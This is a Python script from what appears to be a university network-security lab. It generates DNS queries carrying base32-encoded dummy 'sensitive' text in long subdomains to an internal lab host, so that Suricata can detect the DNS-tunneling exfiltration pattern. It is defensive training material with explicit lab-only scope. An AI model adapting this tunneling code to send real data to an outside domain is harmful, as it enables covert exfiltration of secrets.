#!/usr/bin/env python3
# =============================================================================
# G7 - DNS tunneling (padrao de exfiltracao detectavel)
# -----------------------------------------------------------------------------
# Gera consultas DNS com subdominios LONGOS, onde "dados" ficam codificados em
# base32. E o padrao classico de tunel DNS: muitos labels longos e de alta
# entropia sob um mesmo dominio base.
#
# ESCOPO / ETICA:
#   - Alvo padrao: web-dmz (10.0.1.20), DENTRO da VPC do laboratorio. O trafego
#     e ENCAMINHADO pelo gateway (chain forward) e por isso inspecionado pelo
#     Suricata. NAO existe servidor coletor real: o objetivo e o PADRAO de
#     trafego e a DETECCAO, nao a exfiltracao de verdade (vide ficha do G7).
#   - NUNCA aponte este script para fora da sua VPC (resolvers publicos, outros
#     sites). Isso viola a politica da AWS e zera o trabalho.
#
# Requer root (raw sockets via scapy):  sudo python3 dns_tunnel.py ...
# =============================================================================
import argparse
import base64
import os
import sys
import time
from datetime import datetime, timezone

try:
    from scapy.all import IP, UDP, DNS, DNSQR, send
except Exception as e:  # pragma: no cover
    print(f"[ERRO] scapy nao disponivel: {e}\n  Instale: sudo apt-get install -y python3-scapy", file=sys.stderr)
    sys.exit(1)


def ts() -> str:
    return datetime.now(timezone.utc).astimezone().strftime("%Y-%m-%d %H:%M:%S%z")


def b32_label(data: bytes) -> str:
    """Codifica em base32 sem padding e em minusculas (valido como label DNS)."""
    return base64.b32encode(data).decode().rstrip("=").lower()


def chunks(data: bytes, size: int):
    for i in range(0, len(data), size):
        yield data[i:i + size]


def build_payload(message: str, total: int) -> bytes:
    """Monta um blob de 'dados' a exfiltrar. So para gerar o padrao."""
    base = message.encode()
    if not base:
        base = b"lab-g7-dns-tunnel-demo "
    # Repete ate ter material suficiente para 'total' consultas.
    needed = total * 20
    return (base * ((needed // len(base)) + 1))[:needed]


def main():
    ap = argparse.ArgumentParser(description="G7 DNS tunneling (deteccao de exfiltracao)")
    ap.add_argument("--target", default=os.environ.get("WEB", "10.0.1.20"),
                    help="IP de destino DENTRO da VPC (padrao: web-dmz 10.0.1.20)")
    ap.add_argument("--domain", default=os.environ.get("BASEDOMAIN", "exfil.lab.local"),
                    help="dominio base dos subdominios codificados")
    ap.add_argument("--count", type=int, default=int(os.environ.get("DNS_COUNT", "200")),
                    help="numero de consultas DNS a enviar")
    ap.add_argument("--rate", type=float, default=float(os.environ.get("DNS_RATE", "20")),
                    help="consultas por segundo (intensidade moderada)")
    ap.add_argument("--message", default="segredo-do-grupo-g7-cesar-school",
                    help="texto 'sensivel' codificado nos subdominios")
    ap.add_argument("--dry-run", action="store_true", help="so imprime, nao envia")
    args = ap.parse_args()

    interval = 1.0 / args.rate if args.rate > 0 else 0
    blob = build_payload(args.message, args.count)
    label_bytes = 12  # bytes por label -> ~20 chars base32 (label bem longo)

    print(f"[{ts()}] INICIO DNS tunnel -> {args.target}:53  dominio={args.domain}")
    print(f"[{ts()}] consultas={args.count} taxa={args.rate}/s origem={os.popen('hostname -I').read().strip()}")

    sent = 0
    it = chunks(blob, label_bytes)
    for seq in range(args.count):
        try:
            data = next(it)
        except StopIteration:
            it = chunks(blob, label_bytes)
            data = next(it)
        label = b32_label(data)
        qname = f"{label}.s{seq:04d}.{args.domain}"
        pkt = IP(dst=args.target) / UDP(sport=0, dport=53) / \
            DNS(rd=1, qd=DNSQR(qname=qname, qtype="A"))
        if args.dry_run:
            print(f"  [{seq:04d}] {qname}  (len={len(qname)})")
        else:
            send(pkt, verbose=0)
        sent += 1
        if interval:
            time.sleep(interval)

    print(f"[{ts()}] FIM DNS tunnel: {sent} consultas enviadas a {args.target}")
    print(f"[{ts()}] Dica: no gateway rode  sudo tail /var/log/suricata/fast.log")


if __name__ == "__main__":
    main()
